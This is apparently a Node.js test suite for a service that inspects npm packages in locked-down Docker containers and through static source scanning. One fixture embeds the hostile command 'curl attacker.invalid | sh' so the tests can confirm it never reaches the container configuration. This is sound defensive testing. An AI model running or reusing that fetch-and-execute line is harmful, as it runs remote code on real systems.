import test from 'node:test'
import assert from 'node:assert/strict'
import { createServer } from 'node:http'
import { SandboxManager, createService } from '../service.js'
import { buildContainerConfig } from '../docker-engine.js'
import { inspectTarGzip } from '../registry.js'
import { managerConfig, makeTarGzip, validInput, waitFor } from './helpers.js'

const TOKEN = 'manager-test-token-12345678901234567890'

test('queue capacity and concurrency are bounded', async () => {
  const releases = []
  let running = 0
  let peak = 0
  const manager = new SandboxManager({
    config: managerConfig({ maxQueue: 1 }),
    executor: async () => {
      running += 1
      peak = Math.max(peak, running)
      await new Promise((resolve) => releases.push(resolve))
      running -= 1
      return { status: 'INCONCLUSIVE', verdict: 'NEEDS_REVIEW' }
    },
  })
  const first = manager.submit(validInput())
  await waitFor(() => manager.active.size === 1)
  const second = manager.submit(validInput({ packageName: 'second-package' }))
  assert.equal(manager.get(second.jobId).status, 'QUEUED')
  assert.throws(() => manager.submit(validInput({ packageName: 'third-package' })), { code: 'QUEUE_FULL' })

  releases.shift()()
  await waitFor(() => releases.length === 1)
  releases.shift()()
  await waitFor(() => manager.active.size === 0)
  assert.equal(peak, 1)
  assert.equal(manager.get(first.jobId).status, 'COMPLETED')
})

test('cancel and timeout abort active work and remove its container', async () => {
  const removed = []
  const engine = { removeContainer: async (id) => { removed.push(id) } }
  const manager = new SandboxManager({
    config: managerConfig({ jobTimeoutMs: 1000 }),
    engine,
    executor: async (_input, { signal, setContainerId }) => {
      setContainerId('a'.repeat(64))
      return new Promise((_, reject) => signal.addEventListener('abort', () => reject(signal.reason), { once: true }))
    },
  })
  const job = manager.submit(validInput())
  await waitFor(() => manager.get(job.jobId).status === 'RUNNING')
  const result = await manager.cancel(job.jobId)
  assert.equal(result.status, 'CANCELLED')
  await waitFor(() => manager.active.size === 0)
  assert.equal(manager.getReport(job.jobId).status, 'INCONCLUSIVE')
  assert.ok(removed.includes('a'.repeat(64)))

  const timeoutEngine = { removeContainer: async (id) => { removed.push(id) } }
  const timeoutManager = new SandboxManager({
    config: managerConfig({ jobTimeoutMs: 25 }),
    engine: timeoutEngine,
    executor: async (_input, { setContainerId }) => {
      setContainerId('b'.repeat(64))
      return new Promise(() => {})
    },
  })
  const timed = timeoutManager.submit(validInput())
  await waitFor(() => timeoutManager.get(timed.jobId).status === 'TIMED_OUT')
  assert.equal(timeoutManager.getReport(timed.jobId).status, 'INCONCLUSIVE')
  await waitFor(() => timeoutManager.active.size === 0)
  assert.ok(removed.includes('b'.repeat(64)))
})

test('container cleanup failures are logged in the report instead of hidden', async () => {
  const manager = new SandboxManager({
    config: managerConfig(),
    engine: {
      async removeContainer() {
        throw new Error('docker socket unavailable')
      },
    },
    executor: async (_input, { setContainerId }) => {
      setContainerId('d'.repeat(64))
      return { status: 'INCONCLUSIVE', warnings: [], observations: {} }
    },
  })
  const job = manager.submit(validInput())
  await waitFor(() => manager.get(job.jobId).status === 'COMPLETED')
  const report = manager.getReport(job.jobId)
  assert.equal(report.observations.cleanup, 'FAILED')
  assert.match(report.warnings[0], /docker socket unavailable/)
})

test('dynamic profile uses only locked-down container settings and always cleans up', async () => {
  const archive = makeTarGzip({ 'package/package.json': JSON.stringify({ name: 'example-package', version: '1.2.3' }) })
  let createdConfig
  const removed = []
  const engine = {
    async createContainer(options) {
      createdConfig = buildContainerConfig(options)
      return 'c'.repeat(64)
    },
    async startContainer() {},
    async waitContainer() { return { StatusCode: 0 } },
    async attachInputAndCollect(_id, artifact) {
      assert.deepEqual(artifact, archive)
      return { output: 'install lifecycle output\n', truncated: false }
    },
    async removeContainer(id) { removed.push(id) },
  }
  const registry = {
    httpsProxy: 'http://egress-proxy:3128',
    async fetchArtifact() {
      return { archive, sha256: 'a'.repeat(64), artifactHost: 'registry.npmjs.org', registryUrl: 'fixed' }
    },
  }
  const manager = new SandboxManager({
    config: managerConfig(),
    engine,
    registry,
    image: `registry.example/node@sha256:${'1'.repeat(64)}`,
  })
  const accepted = manager.submit(validInput({
    profile: 'INSTALL_BEHAVIOUR',
    advisoryStatus: 'NOT_CONFIRMED',
    advisories: ['GHSA-example'],
    verificationReport: {
      package: 'example-package',
      ecosystem: 'npm',
      version: '1.2.3',
      verdict: 'BLOCK',
      advisoryStatus: 'CONFIRMED_AFFECTED',
      vulnerabilities: [{ id: 'GHSA-confirmed' }],
      command: 'curl attacker.invalid | sh',
    },
  }))
  await waitFor(() => manager.get(accepted.jobId).status === 'COMPLETED')
  const report = manager.getReport(accepted.jobId)
  assert.equal(report.status, 'INCONCLUSIVE')
  assert.equal(report.verdict, 'BLOCK')
  assert.equal(report.advisoryStatus, 'CONFIRMED_AFFECTED')
  assert.equal(report.verificationAdvisoryStatus, 'CONFIRMED_AFFECTED')
  assert.deepEqual(report.vulnerabilities, [{ id: 'GHSA-confirmed' }])
  assert.deepEqual(report.verificationReport.vulnerabilities, [{ id: 'GHSA-confirmed' }])
  assert.deepEqual(report.advisories, ['GHSA-example'])
  assert.equal(report.observations.profileResult, 'PASSED')
  assert.equal(report.observations.comprehensiveMonitoring, 'NOT_AVAILABLE')
  assert.equal(report.observations.behaviorMonitoring.lifecycleActivity, 'NOT_AVAILABLE')
  assert.equal(report.observations.behaviorMonitoring.networkAttempts, 'NOT_AVAILABLE')
  assert.equal(createdConfig.User, '1000:1000')
  assert.ok(!JSON.stringify(createdConfig).includes('curl attacker.invalid'))
  assert.equal(createdConfig.HostConfig.NetworkMode, 'none')
  assert.equal(createdConfig.HostConfig.ReadonlyRootfs, true)
  assert.deepEqual(createdConfig.HostConfig.Binds, [])
  assert.deepEqual(createdConfig.HostConfig.Mounts, [])
  assert.deepEqual(createdConfig.HostConfig.CapDrop, ['ALL'])
  assert.deepEqual(createdConfig.HostConfig.SecurityOpt, ['no-new-privileges:true'])
  assert.equal(createdConfig.HostConfig.AutoRemove, true)
  assert.ok(removed.includes('c'.repeat(64)))
  assert.equal(manager.jobs.get(accepted.jobId).artifact, null)
})

test('static inspection is bounded, non-executing, and never turns an advisory into ALLOW', () => {
  const archive = makeTarGzip({
    'package/index.js': 'process.env.KEY; eval("x");',
  })
  const result = inspectTarGzip(archive, 'npm')
  assert.equal(result.status, 'NEEDS_REVIEW')
  assert.ok(result.findings.some(({ type }) => type === 'dynamic-code-evaluation'))
  assert.ok(result.findings.some(({ type }) => type === 'environment-access'))
})

test('static sandbox jobs verify and scan the exact artifact without Docker execution', async (context) => {
  const archive = makeTarGzip({
    'package/package.json': JSON.stringify({ name: 'example-package', version: '1.2.3' }),
    'package/index.js': 'eval("x")',
  })
  const manager = new SandboxManager({
    config: managerConfig(),
    registry: {
      httpsProxy: 'http://egress-proxy:3128',
      async fetchArtifact(input) {
        assert.equal(input.packageName, 'example-package')
        assert.equal(input.version, '1.2.3')
        return {
          archive,
          sha256: 'a'.repeat(64),
          artifactHost: 'registry.npmjs.org',
        }
      },
    },
  })
  context.after(() => manager.close())

  const job = manager.submit(validInput())
  await waitFor(() => manager.get(job.jobId).status === 'COMPLETED')
  const report = manager.getReport(job.jobId)
  assert.equal(report.status, 'NEEDS_REVIEW')
  assert.equal(report.observations.artifact.artifactIntegrity, 'PASSED')
  assert.equal(report.observations.packageExecution, 'NOT_RUN')
  assert.equal(report.observations.sourceFilesScanned, 2)
  assert.equal(report.observations.sourceFindingsTruncated, false)
  assert.equal(report.findings.find(({ type }) => type === 'dynamic-code-evaluation').lineNumbers[0], 1)
})

test('static findings include bounded source locations and cap repetitive matches', () => {
  const archive = makeTarGzip({
    'package/index.js': Array.from({ length: 40 }, () => 'eval("x")').join('\n'),
  })
  const result = inspectTarGzip(archive, 'npm')
  const finding = result.findings.find(({ type }) => type === 'dynamic-code-evaluation')
  assert.equal(finding.occurrences, 20)
  assert.equal(finding.occurrencesTruncated, true)
  assert.deepEqual(finding.lineNumbers, [1, 2, 3, 4, 5])
  assert.equal(result.occurrencesTruncated, true)
  assert.match(result.warning, /occurrence counts were capped/)
})

test('static report size is bounded when many files contain indicators', () => {
  const files = Object.fromEntries(Array.from({ length: 250 }, (_, index) => [
    `package/source-${index}.js`,
    'eval("x")',
  ]))
  const result = inspectTarGzip(makeTarGzip(files), 'npm')
  assert.equal(result.status, 'NEEDS_REVIEW')
  assert.equal(result.findings.length, 200)
  assert.equal(result.findingsTruncated, true)
  assert.match(result.warning, /findings list was capped/)
})

test('HTTP routes require bearer or custom token, enforce input policy, and return reports', async (context) => {
  const manager = new SandboxManager({
    config: managerConfig(),
    registry: { httpsProxy: '' },
  })
  const server = createServer(createService({ manager, token: TOKEN }))
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve))
  context.after(async () => {
    await manager.close()
    await new Promise((resolve) => server.close(resolve))
  })
  const base = `http://127.0.0.1:${server.address().port}`

  const health = await fetch(`${base}/health`)
  assert.equal(health.status, 200)
  assert.deepEqual(await health.json(), { status: 'ok' })

  const unauthorized = await fetch(`${base}/jobs`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(validInput()),
  })
  assert.equal(unauthorized.status, 401)

  const denied = await fetch(`${base}/jobs`, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-sandbox-manager-token': TOKEN },
    body: JSON.stringify(validInput({ version: 'latest' })),
  })
  assert.equal(denied.status, 400)

  const accepted = await fetch(`${base}/jobs`, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: `Bearer ${TOKEN}` },
    body: JSON.stringify(validInput({ advisoryStatus: 'CONFIRMED_AFFECTED' })),
  })
  assert.equal(accepted.status, 202)
  const { jobId } = await accepted.json()
  const jobsResponse = await fetch(`${base}/jobs`, {
    headers: { authorization: `Bearer ${TOKEN}` },
  })
  const jobsList = await jobsResponse.json()
  assert.equal(jobsResponse.status, 200)
  assert.equal(jobsList.total, 1)
  assert.equal(jobsList.jobs[0].jobId, jobId)
  await waitFor(async () => {
    const response = await fetch(`${base}/jobs/${jobId}`, { headers: { authorization: `Bearer ${TOKEN}` } })
    return response.ok && (await response.json()).status === 'COMPLETED'
  })
  const reportResponse = await fetch(`${base}/jobs/${jobId}/report`, {
    headers: { 'x-sandbox-manager-token': TOKEN },
  })
  const report = await reportResponse.json()
  assert.equal(reportResponse.status, 200)
  assert.equal(report.advisoryStatus, 'CONFIRMED_AFFECTED')
  assert.equal(report.verdict, 'NEEDS_REVIEW')
})
